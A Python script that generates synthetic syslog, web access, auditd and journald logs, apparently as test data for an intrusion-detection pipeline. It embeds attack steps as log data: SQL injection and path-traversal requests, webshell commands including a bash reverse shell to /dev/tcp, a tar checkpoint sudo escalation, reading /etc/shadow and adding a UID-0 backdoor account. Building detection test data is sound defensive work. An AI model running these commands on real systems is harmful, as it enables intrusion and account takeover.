#!/usr/bin/env python3
"""generate the synthetic logs used by `cargo run -- demo` and the dataset tests.

linux, macos and windows are syslog lines, web is an online shop: the access log of its web server, and what auditd
and journald noted on the same machine. each folder mixes quiet background noise with one attack story so the
pipeline has something real to find. output is deterministic (fixed seed), and all addresses are private ones or come
from the ranges reserved for documentation.

usage: python scripts/generate_testdata.py
"""

from __future__ import annotations

import json
import random
import shlex
from datetime import datetime, timedelta, timezone
from itertools import groupby, zip_longest
from pathlib import Path
from urllib.parse import quote_plus

ROOT = Path(__file__).resolve().parent.parent / "testdata"
rng = random.Random(1337)

# documentation ranges (rfc 5737). they belong to nobody and the engine lists them by default
BAD = ["203.0.113.66", "198.51.100.23", "203.0.113.42", "192.0.2.100", "198.51.100.77"]
LAN = [f"10.0.{a}.{b}" for a in (4, 8, 12) for b in (11, 23, 37, 54, 76)]


def stamp(t: datetime) -> str:
    # syslog pads single digit days with a space, which is what %e would do
    return f"{t:%b} {t.day:>2} {t:%H:%M:%S}"


class Log:
    def __init__(self, start: datetime) -> None:
        self.t = start
        self.lines: list[str] = []

    def tick(self, lo: int = 4, hi: int = 90) -> None:
        self.t += timedelta(seconds=rng.randint(lo, hi))

    def add(self, host: str, proc: str, msg: str, lo: int = 4, hi: int = 90) -> None:
        self.tick(lo, hi)
        pid = rng.randint(300, 32000)
        self.lines.append(f"{stamp(self.t)} {host} {proc}[{pid}]: {msg}")

    def write(self, path: Path) -> None:
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text("\n".join(self.lines) + "\n", encoding="ascii", newline="\n")


def linux() -> None:
    auth = Log(datetime(2026, 11, 28, 6, 0, 0))
    sys_ = Log(datetime(2026, 11, 28, 6, 0, 0))
    hosts = ["web-prod-01", "db-prod-02"]

    for _ in range(60):
        h = rng.choice(hosts)
        ip = rng.choice(LAN)
        auth.add(h, "sshd", f"Accepted publickey for deploy from {ip} port {rng.randint(40000, 60000)} ssh2")
        auth.add(h, "sshd", "pam_unix(sshd:session): session opened for user deploy by (uid=0)", 1, 3)
        sys_.add(h, "CRON", "(root) CMD (/usr/lib/php/sessionclean)")
        sys_.add(h, "systemd", rng.choice([
            "Started Daily apt download activities.",
            "Started Rotate log files.",
            "Finished Cleanup of Temporary Directories.",
        ]))

    # brute force burst from a listed address, then a foothold on the backup account
    for _ in range(24):
        user = rng.choice(["root", "admin", "backup", "postgres"])
        auth.add("web-prod-01", "sshd", f"Failed password for {user} from {BAD[0]} port {rng.randint(30000, 65000)} ssh2", 2, 9)
    for user in ["oracle", "test", "ubuntu", "git"]:
        auth.add("web-prod-01", "sshd", f"Invalid user {user} from {BAD[1]} port {rng.randint(30000, 65000)}", 3, 12)
    auth.add("web-prod-01", "sshd", f"Accepted password for backup from {BAD[0]} port 51122 ssh2", 20, 40)
    auth.add("web-prod-01", "sudo", "backup : TTY=pts/1 ; PWD=/home/backup ; USER=root ; COMMAND=/bin/bash", 30, 60)
    auth.add("web-prod-01", "sudo", "backup : TTY=pts/1 ; PWD=/root ; USER=root ; COMMAND=/usr/bin/apt install nmap", 20, 40)
    sys_.t = auth.t
    sys_.add("web-prod-01", "nmap", "Starting Nmap 7.94 scan of 10.0.8.0/24", 20, 40)
    sys_.add("web-prod-01", "hydra", "hydra v9.5 started against 10.0.8.23 ssh", 30, 90)
    sys_.add("web-prod-01", "kernel", "segfault in libc.so.6 error 4", 30, 90)

    for _ in range(25):
        h = rng.choice(hosts)
        sys_.add(h, "systemd", "Started Session of user deploy.")
        auth.add(h, "sshd", f"Accepted publickey for deploy from {rng.choice(LAN)} port {rng.randint(40000, 60000)} ssh2")

    auth.write(ROOT / "linux" / "auth.log")
    sys_.write(ROOT / "linux" / "syslog")


def macos() -> None:
    sec = Log(datetime(2026, 11, 29, 8, 30, 0))
    sys_ = Log(datetime(2026, 11, 29, 8, 30, 0))
    hosts = ["mbp-design-04", "mbp-eng-11"]

    for _ in range(55):
        h = rng.choice(hosts)
        sys_.add(h, "com.apple.xpc.launchd", "Service started: com.apple.mdworker.shared")
        sys_.add(h, "configd", "network changed: v4(en0:10.0.12.37) dns proxy", 2, 20)
        sec.add(h, "sshd", f"Accepted publickey for maya from {rng.choice(LAN)} port {rng.randint(40000, 60000)} ssh2")

    for _ in range(12):
        sec.add("mbp-eng-11", "sshd", f"Failed password for maya from {BAD[3]} port {rng.randint(30000, 65000)} ssh2", 3, 15)
    sec.add("mbp-eng-11", "sudo", "maya : TTY=ttys002 ; PWD=/Users/maya ; USER=root ; COMMAND=/usr/bin/dscl . -list /Users", 40, 90)
    sys_.t = sec.t
    sys_.add("mbp-eng-11", "john", "Loaded 14 hashes, crack session started", 30, 60)
    sys_.add("mbp-eng-11", "nc", "listening started on 0.0.0.0 4444", 30, 60)

    for _ in range(20):
        sys_.add(rng.choice(hosts), "softwareupdated", "Scan completed, no updates available")

    sec.write(ROOT / "macos" / "secure.log")
    sys_.write(ROOT / "macos" / "system.log")


def windows() -> None:
    # windows events forwarded to syslog (nxlog style) plus the windows openssh server
    sec = Log(datetime(2026, 11, 30, 9, 0, 0))
    sys_ = Log(datetime(2026, 11, 30, 9, 0, 0))
    hosts = ["WIN-DC01", "WIN-WS07", "WIN-WS12"]

    for _ in range(50):
        h = rng.choice(hosts)
        sec.add(h, "sshd", f"Accepted password for svc_backup from {rng.choice(LAN)} port {rng.randint(40000, 60000)} ssh2")
        sys_.add(h, "Service_Control_Manager", "The Windows Update service entered the running state.")
        sys_.add(h, "Microsoft-Windows-Winlogon", "User logon notification for customer experience program", 2, 20)

    for _ in range(18):
        user = rng.choice(["administrator", "svc_sql", "jdoe"])
        sec.add("WIN-DC01", "sshd", f"Failed password for {user} from {BAD[2]} port {rng.randint(30000, 65000)} ssh2", 2, 8)
    sec.add("WIN-DC01", "sshd", f"Failed password for jdoe from {BAD[4]} port 50331 ssh2", 5, 15)
    sec.add("WIN-DC01", "sudo", "jdoe : TTY=console ; PWD=C:/Users/jdoe ; USER=SYSTEM ; COMMAND=net localgroup administrators jdoe /add", 30, 60)
    sys_.t = sec.t
    sys_.add("WIN-WS07", "hashcat.exe", "Session started, cracking ntlm hashes from dump.txt", 40, 80)
    sys_.add("WIN-WS07", "powershell.exe", "Script block exec: IEX (New-Object Net.WebClient).DownloadString", 20, 40)
    sys_.add("WIN-WS12", "masscan.exe", "Starting masscan 1.3 scan of 10.0.0.0/16", 20, 40)

    for _ in range(20):
        sys_.add(rng.choice(hosts), "Microsoft-Windows-Kernel-General", "The system time was synchronized.")

    sec.write(ROOT / "windows" / "security.log")
    sys_.write(ROOT / "windows" / "system.log")


# an online shop. a stranger looks for pages that do not exist, tries the usual attacks, finds an upload that
# takes scripts as well as pictures, and sends commands to the script
INTRUDER = "203.0.113.50"
# the person who looks after the shop, over a vpn. the engine's list of bad addresses has the ranges for documentation
MARIA = "10.8.0.20"
SHOP = "shop-01"
SCRIPT = "/uploads/avatars/me.php"
UPLOADS = "/var/www/html/uploads/avatars"
# sudo lets the shop make backups with tar, which can be told to start any program
BACKUP = ("tar", "-cf", "/dev/null", "/dev/null", "--checkpoint=1", "--checkpoint-action=exec=/bin/sh")
# minutes after ten, and what was typed into the script
TYPED = [
    (17, "id"),
    (18, "uname -a"),
    (19, "cat /etc/passwd"),
    (21, "ls -la /var/www/html"),
    (24, f"bash -c 'bash -i >& /dev/tcp/{INTRUDER}/4444 0>&1'"),
]


def at(hour: int, minute: int, second: int = 0) -> datetime:
    return datetime(2026, 12, 1, hour, minute, second)


class AccessLog:
    """the combined format of apache, on a server that lives an hour ahead of utc"""

    def __init__(self) -> None:
        self.entries: list[tuple[datetime, str]] = []

    def add(self, t: datetime, ip: str, request: str, status: int, size: int | str, agent: str, user: str = "-") -> None:
        local = t + timedelta(hours=1)
        line = f'{ip} - {user} [{local:%d/%b/%Y:%H:%M:%S} +0100] "{request}" {status} {size} "-" "{agent}"'
        self.entries.append((t, line))

    def write(self, path: Path) -> None:
        path.parent.mkdir(parents=True, exist_ok=True)
        # requests that arrive in the same second stay in the order they were made
        lines = [line for _, line in sorted(self.entries, key=lambda e: e[0])]
        path.write_text("\n".join(lines) + "\n", encoding="ascii", newline="\n")


def shop_visits(log: AccessLog, rng: random.Random) -> None:
    # apache writes quotes inside a field as \", and what is not ascii as \x..
    agents = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
        'Mozilla/5.0 (Linux; Android 14; \\"Fold\\" 5) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
    ]
    pages = [
        ("/", 8240),
        ("/shoes", 15410),
        ("/shoes/trail-7", 9830),
        ("/caf%C3%A9-cups", 7715),
        ("/search?q=blue+shoes", 6120),
        ("/search?q=rock+%26+roll%20shirt", 5930),
        ("/cart", 4310),
    ]
    visitors = [f"192.0.2.{n}" for n in (17, 34, 58, 91, 133)] + ["2001:db8:4f2::1d", "2001:db8:a1:7::c0de"]
    for _ in range(34):
        ip, agent = rng.choice(visitors), rng.choice(agents)
        t = at(6, 0) + timedelta(seconds=rng.randint(0, 8 * 3600))
        for page, size in rng.sample(pages, rng.randint(2, 5)):
            log.add(t, ip, f"GET {page} HTTP/1.1", 200, size + rng.randint(-40, 40), agent)
            log.add(t, ip, "GET /assets/shop.css HTTP/1.1", rng.choice([200, 304]), 18211, agent)
            t += timedelta(seconds=rng.randint(8, 95))
        if rng.random() < 0.3:
            log.add(t, ip, "POST /cart HTTP/1.1", 302, 0, agent)
        if rng.random() < 0.3:
            log.add(t, ip, "GET /favicon.ico HTTP/1.1", 404, 196, agent)
    for minute in range(0, 8 * 60, 10):
        log.add(at(6, 0) + timedelta(minutes=minute), "192.0.2.10", "GET /health HTTP/1.1", 200, 2, "uptime-check/2.1")
    for minute in (12, 14, 19):
        log.add(at(8, minute), MARIA, "GET /backoffice/orders HTTP/1.1", 200, 22107, agents[0], "maria")
    # what reaches every server on the internet: a connection that says nothing, and one that speaks tls to the wrong port
    log.add(at(7, 41, 3), "198.51.100.200", "-", 408, "-", "-")
    log.add(at(7, 41, 9), "198.51.100.200", "\\x16\\x03\\x01\\x05\\xa8\\x01", 400, 484, "-")


def web() -> None:
    # numbers of its own, so that a change here leaves the other logs as they are
    rng = random.Random(1201)
    log = AccessLog()
    shop_visits(log, rng)
    # a stranger who tries one thing and goes
    for target in ("/index.php?id=1'%20AND%201=1--", "/index.php?id=1%27%20UNION%20SELECT%20user,password%20FROM%20users--"):
        log.add(at(7, 41, 20), "198.51.100.200", f"GET {target} HTTP/1.1", 404, 196, "Mozilla/5.0")

    agent = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
    t = at(10, 2)
    for name in (
        "admin", "administrator", "backup", "backup.zip", "config.php", "console", "db.sql", "debug", "dev", "dump.sql",
        "info.php", "install", "login.php", "manager/html", "old", "phpinfo.php", "phpmyadmin/", "private", "server-status",
        "setup.php", "shell.php", "staging", "test", "test.php", "tmp", "upload.php", "vendor/", "wp-admin/", "wp-login.php",
        ".env", ".git/config",
    ):
        t += timedelta(seconds=rng.randint(0, 2))
        log.add(t, INTRUDER, f"GET /{name} HTTP/1.1", 403 if name == "server-status" else 404, 196, agent)
    for minute, target in (
        (9, "/shoes?color=1%27%20OR%20%271%27=%271"),
        (10, "/shoes?color=1%27%20AND%20SLEEP(5)--%20-"),
        (11, "/download?file=../../../../../../etc/passwd"),
        (12, "/download?file=%252e%252e/%252e%252e/%252e%252e/etc/passwd"),
    ):
        log.add(at(10, minute, rng.randint(0, 59)), INTRUDER, f"GET {target} HTTP/1.1", 403, 199, agent)
    log.add(at(10, 14, 5), INTRUDER, "GET /account/avatar HTTP/1.1", 200, 3120, agent)
    log.add(at(10, 16, 31), INTRUDER, "POST /account/avatar HTTP/1.1", 302, 0, agent)
    log.add(at(10, 16, 44), INTRUDER, f"GET {SCRIPT} HTTP/1.1", 200, 0, agent)
    for minute, command in TYPED:
        target = f"{SCRIPT}?cmd={quote_plus(command)}"
        log.add(at(10, minute, 12), INTRUDER, f"GET {target} HTTP/1.1", 200, 40 + rng.randint(10, 900), agent)
    log.add(at(10, 41, 51), INTRUDER, f"GET {SCRIPT}?say=1 HTTP/1.1", 200, 0, agent)
    log.write(ROOT / "web" / "access.log")


class AuditLog:
    """what auditd writes on the shop's machine when it notes every started program, with name_format = hostname"""

    IDS = {"root": 0, "www-data": 33, "maria": 1000, "unset": 4294967295}

    def __init__(self, rng: random.Random) -> None:
        self.rng = rng
        self.events: list[tuple[datetime, list[str]]] = []

    def run(self, t: datetime, user: str, exe: str, *arguments: str, signed_in: str = "unset", cwd: str = "/", tty: str = "(none)") -> None:
        name = arguments[0].rsplit("/", 1)[-1].lstrip("-")
        # sudo and passwd run with the rights of root, whoever starts them
        accounts = {kind: user for kind in ("UID", "GID", "EUID", "SUID", "FSUID", "EGID", "SGID", "FSGID")}
        if name in ("sudo", "passwd"):
            accounts |= {kind: "root" for kind in ("EUID", "SUID", "FSUID")}
        auid = self.IDS[signed_in]
        ids = " ".join(f"{kind.lower()}={self.IDS[account]}" for kind, account in accounts.items())
        names = " ".join(f'{kind}="{account}"' for kind, account in accounts.items())
        pid = self.rng.randint(900, 32000)
        fields = [
            f"SYSCALL {{}} arch=c000003e syscall=59 success=yes exit=0 a0=55{self.rng.getrandbits(40):010x} "
            f"a1=55{self.rng.getrandbits(40):010x} a2=55{self.rng.getrandbits(40):010x} a3=7f{self.rng.getrandbits(40):010x} "
            f"items=2 ppid={pid - self.rng.randint(1, 80)} pid={pid} auid={auid} {ids} tty={tty} ses={3 if signed_in == 'maria' else auid} "
            f'comm={self.field(name[:15])} exe="{exe}" subj=unconfined key="programs"'
            f'\x1dARCH=x86_64 SYSCALL=execve AUID="{signed_in}" {names}',
            f"EXECVE {{}} argc={len(arguments)} " + " ".join(f"a{i}={self.field(a)}" for i, a in enumerate(arguments)),
            f'CWD {{}} cwd="{cwd}"',
            f'PATH {{}} item=0 name="{exe}" inode={self.rng.randint(1000, 9000)} dev=08:01 mode=0100755 ouid=0 ogid=0 '
            f'rdev=00:00 nametype=NORMAL\x1dOUID="root" OGID="root"',
            f"PROCTITLE {{}} proctitle={chr(0).join(arguments).encode().hex().upper()[:256]}",
        ]
        self.events.append((t, fields))

    @staticmethod
    def field(text: str) -> str:
        """the kernel writes everything with a space, a quote or an odd character in it as hex"""
        plain = all("!" <= c <= "~" and c != '"' for c in text)
        return f'"{text}"' if plain else text.encode().hex().upper()

    def write(self, path: Path) -> None:
        serial = 4100
        lines = []
        self.events.sort(key=lambda e: e[0])
        for t, same_moment in groupby(self.events, key=lambda e: e[0]):
            records = []
            for _, fields in same_moment:
                serial += self.rng.randint(1, 4)
                audit = f"msg=audit({t.replace(tzinfo=timezone.utc).timestamp():.3f}:{serial}):"
                records.append([f"node={SHOP} type={record.format(audit)}" for record in fields])
            # two processors write at once, so the records of their events mix
            lines += [record for row in zip_longest(*records) for record in row if record]
        # the file before this one was full after the first record
        path.write_text("\n".join(lines[1:]) + "\n", encoding="ascii", newline="\n")


def web_commands() -> None:
    rng = random.Random(1202)
    log = AuditLog(rng)
    for hour in range(6, 14):
        for minute in (9, 39):
            t = at(hour, minute, 1) + timedelta(milliseconds=rng.randint(100, 900))
            log.run(t, "root", "/usr/bin/dash", "/bin/sh", "-c", "[ -x /usr/lib/php/sessionclean ] && /usr/lib/php/sessionclean")
            log.run(t + timedelta(milliseconds=4), "root", "/usr/bin/dash", "/bin/sh", "/usr/lib/php/sessionclean")
        # both in the same millisecond
        t = at(hour, 17, 1) + timedelta(milliseconds=rng.randint(100, 900))
        log.run(t, "root", "/usr/bin/dash", "/bin/sh", "-c", "cd / && run-parts --report /etc/cron.hourly")
        log.run(t, "www-data", "/usr/bin/dash", "/bin/sh", "-c", "php /var/www/html/cron.php > /dev/null 2>&1")
        log.run(t + timedelta(milliseconds=5), "www-data", "/usr/bin/php8.2", "php", "/var/www/html/cron.php")
        log.run(t + timedelta(milliseconds=6), "root", "/usr/bin/run-parts", "run-parts", "--report", "/etc/cron.hourly")
    # the shop makes small pictures out of big ones, so commands of its account are nothing special
    for minute in (21, 88, 190, 316, 401):
        t = at(6, 0, rng.randint(0, 59)) + timedelta(minutes=minute, milliseconds=rng.randint(0, 999))
        big, small = f"/tmp/php{rng.getrandbits(24):06x}", f"/var/www/html/uploads/avatars/{rng.randint(100, 999)}.jpg"
        log.run(t, "www-data", "/usr/bin/dash", "sh", "-c", f"convert '{big}' -resize 200x200 '{small}'", cwd="/var/www/html")
        log.run(t + timedelta(milliseconds=3), "www-data", "/usr/bin/convert-im6.q16", "convert", big, "-resize", "200x200", small, cwd="/var/www/html")
    # the person who looks after it
    for minute, user, exe, arguments in (
        (4, "maria", "/usr/bin/bash", ("-bash",)),
        (5, "maria", "/usr/bin/less", ("less", "/var/log/apache2/error.log")),
        (7, "maria", "/usr/bin/sudo", ("sudo", "systemctl", "reload", "apache2")),
        (7, "root", "/usr/bin/systemctl", ("systemctl", "reload", "apache2")),
    ):
        t = at(8, minute, 20 if user == "maria" else 23)
        log.run(t, user, exe, *arguments, signed_in="maria", cwd="/home/maria", tty="pts0")

    programs = {"id": "/usr/bin/id", "uname": "/usr/bin/uname", "cat": "/usr/bin/cat", "ls": "/usr/bin/ls", "bash": "/usr/bin/bash"}
    for minute, command in TYPED:
        t = at(10, minute, 12) + timedelta(milliseconds=rng.randint(20, 90))
        log.run(t, "www-data", "/usr/bin/dash", "sh", "-c", command, cwd=UPLOADS)
        words = shlex.split(command)
        log.run(t + timedelta(milliseconds=2), "www-data", programs[words[0]], *words, cwd=UPLOADS)
    log.run(at(10, 24, 13), "www-data", "/usr/bin/bash", "bash", "-i", cwd=UPLOADS)
    # from here on the stranger types into a shell of the server
    for minute, user, exe, arguments in (
        (26, "www-data", "/usr/bin/python3.11", ("python3", "-c", 'import pty; pty.spawn("/bin/bash")')),
        (26, "www-data", "/usr/bin/bash", ("/bin/bash",)),
        (28, "www-data", "/usr/bin/sudo", ("sudo", "-l")),
        (31, "www-data", "/usr/bin/sudo", ("sudo", *BACKUP)),
        (31, "root", "/usr/bin/tar", BACKUP),
        (31, "root", "/usr/bin/dash", ("/bin/sh", "-c", "/bin/sh")),
        (32, "root", "/usr/bin/id", ("id",)),
        (33, "root", "/usr/bin/cat", ("cat", "/etc/shadow")),
        (35, "root", "/usr/sbin/useradd", ("useradd", "-o", "-u", "0", "-g", "0", "-M", "-d", "/root", "-s", "/bin/bash", "support")),
        (36, "root", "/usr/bin/passwd", ("passwd", "support")),
    ):
        started = len(log.events)
        t = at(10, minute, 30) + timedelta(milliseconds=17 * started)
        log.run(t, user, exe, *arguments, cwd=UPLOADS, tty="pts1" if minute > 26 else "(none)")
    log.write(ROOT / "web" / "audit.log")


class Journal:
    """journald on the shop's machine, as `journalctl -o json` prints it"""

    IDS = {"root": 0, "www-data": 33, "maria": 1000}
    FILES = {
        "cron": "/usr/sbin/cron",
        "passwd": "/usr/bin/passwd",
        "php-fpm8.2": "/usr/sbin/php-fpm8.2",
        "sshd": "/usr/sbin/sshd",
        "sudo": "/usr/bin/sudo",
        "systemd": "/usr/lib/systemd/systemd",
        "useradd": "/usr/sbin/useradd",
    }

    def __init__(self, rng: random.Random) -> None:
        self.rng = rng
        self.boot = f"{rng.getrandbits(128):032x}"
        self.entries: list[tuple[datetime, dict]] = []

    def add(self, t: datetime, name: str, message: str | list | None, user: str = "root", program: str = "", via: str = "syslog") -> None:
        t += timedelta(microseconds=self.rng.randint(0, 999_999))
        micros = (t - datetime(1970, 1, 1)) // timedelta(microseconds=1)
        pid, uid = str(self.rng.randint(900, 32000)), str(self.IDS[user])
        entry = {
            "__CURSOR": f"s={self.boot};i={len(self.entries) + 40961:x};t={micros:x};x={self.rng.getrandbits(64):x}",
            "__REALTIME_TIMESTAMP": str(micros + self.rng.randint(15, 90)),
            "__MONOTONIC_TIMESTAMP": str(micros - 1795900000000000),
            "_BOOT_ID": self.boot,
            "_HOSTNAME": SHOP,
            "_TRANSPORT": via,
            "PRIORITY": "4" if via == "kernel" else "6",
            "SYSLOG_IDENTIFIER": name,
            "MESSAGE": message,
            "_SOURCE_REALTIME_TIMESTAMP": str(micros),
        }
        if via != "kernel":
            # what starts with _ is from journald itself
            program = program or name
            entry |= {"SYSLOG_PID": pid, "_PID": pid, "_UID": uid, "_GID": uid, "_COMM": program, "_EXE": self.FILES[program]}
        self.entries.append((t, entry))

    def write(self, path: Path) -> None:
        lines = [json.dumps(entry) for _, entry in sorted(self.entries, key=lambda e: e[0])]
        path.write_text("\n".join(lines) + "\n", encoding="ascii", newline="\n")


def web_journal() -> None:
    rng = random.Random(1203)
    log = Journal(rng)
    for hour in range(6, 14):
        for minute in (9, 39):
            log.add(at(hour, minute, 2), "systemd", "Finished phpsessionclean.service - Clean php session files.")
        for user, command in (("root", "cd / && run-parts --report /etc/cron.hourly"), ("www-data", "php /var/www/html/cron.php > /dev/null 2>&1")):
            t = at(hour, 17, 1)
            log.add(t, "CRON", f"pam_unix(cron:session): session opened for user {user}(uid={Journal.IDS[user]}) by (uid=0)", program="cron")
            log.add(t + timedelta(seconds=1), "CRON", f"({user}) CMD ({command})", program="cron")
            log.add(t + timedelta(seconds=3), "CRON", f"pam_unix(cron:session): session closed for user {user}", program="cron")
        scanner = f"198.51.100.{rng.randint(120, 199)}"
        port = rng.choice([23, 445, 3389, 6379])
        log.add(
            at(hour, rng.randint(20, 58)), "kernel",
            f"[UFW BLOCK] IN=eth0 OUT= SRC={scanner} DST=192.0.2.80 LEN=40 TTL=241 PROTO=TCP SPT={rng.randint(30000, 60000)} DPT={port} SYN",
            via="kernel",
        )
    # what a program prints does not have to be text. then it comes as a list of bytes, and not at all when it is long
    log.add(at(7, 12, 40), "shop", list("order 4711 paid by Zo\u00eb".encode("latin-1")), user="www-data", program="php-fpm8.2", via="stdout")
    log.add(at(7, 13, 5), "shop", None, user="www-data", program="php-fpm8.2", via="stdout")
    for minute, port in ((33, 53122), (34, 53140)):
        log.add(at(7, minute, 9), "sshd", f"Invalid user admin from 198.51.100.200 port {port}")
        log.add(at(7, minute, 10), "sshd", f"Connection closed by invalid user admin 198.51.100.200 port {port} [preauth]")

    key = "ED25519 SHA256:2wq1Zc0n8mJb7y5Tq9r3uV6xK4hD1sFgLpEaRtYiOo8"
    log.add(at(8, 4, 18), "sshd", f"Accepted publickey for maria from {MARIA} port 51514 ssh2: {key}")
    log.add(at(8, 4, 19), "sshd", "pam_unix(sshd:session): session opened for user maria(uid=1000) by maria(uid=0)")
    log.add(at(8, 7, 20), "sudo", "    maria : TTY=pts/0 ; PWD=/home/maria ; USER=root ; COMMAND=/usr/bin/systemctl reload apache2", user="maria")
    log.add(at(8, 7, 21), "sudo", "pam_unix(sudo:session): session opened for user root(uid=0) by maria(uid=1000)")
    log.add(at(8, 7, 23), "systemd", "Reloaded apache2.service - The Apache HTTP Server.")
    # after the login sshd goes on as the user, and root closes the session
    log.add(at(8, 52, 6), "sshd", f"Received disconnect from {MARIA} port 51514:11: disconnected by user", user="maria")
    log.add(at(8, 52, 7), "sshd", f"Disconnected from user maria {MARIA} port 51514", user="maria")
    log.add(at(8, 52, 8), "sshd", "pam_unix(sshd:session): session closed for user maria")

    who = f"www-data : TTY=pts/1 ; PWD={UPLOADS} ; USER=root ; COMMAND="
    log.add(at(10, 28, 30), "sudo", f" {who}list", user="www-data")
    log.add(at(10, 31, 30), "sudo", f" {who}/usr/bin/{' '.join(BACKUP)}", user="www-data")
    log.add(at(10, 31, 31), "sudo", "pam_unix(sudo:session): session opened for user root(uid=0) by (uid=33)")
    log.add(at(10, 35, 30), "useradd", "new user: name=support, UID=0, GID=0, home=/root, shell=/bin/bash, from=/dev/pts/1")
    log.add(at(10, 36, 34), "passwd", "pam_unix(passwd:chauthtok): password changed for support")
    log.add(at(10, 38, 10), "sshd", f"Accepted password for support from {INTRUDER} port 40122 ssh2")
    log.add(at(10, 38, 11), "sshd", "pam_unix(sshd:session): session opened for user support(uid=0) by support(uid=0)")
    # an entry that points at somebody else. the script on the website wrote it, with syslog() in the name of sshd
    log.add(at(10, 41, 52), "sshd", f"Accepted publickey for maria from {MARIA} port 51702 ssh2: {key}", user="www-data", program="php-fpm8.2")
    log.write(ROOT / "web" / "journal.json")


if __name__ == "__main__":
    linux()
    macos()
    windows()
    web()
    web_commands()
    web_journal()
    total = sum(len(p.read_text().splitlines()) for p in ROOT.rglob("*") if p.is_file())
    print(f"wrote {total} lines into {ROOT}")
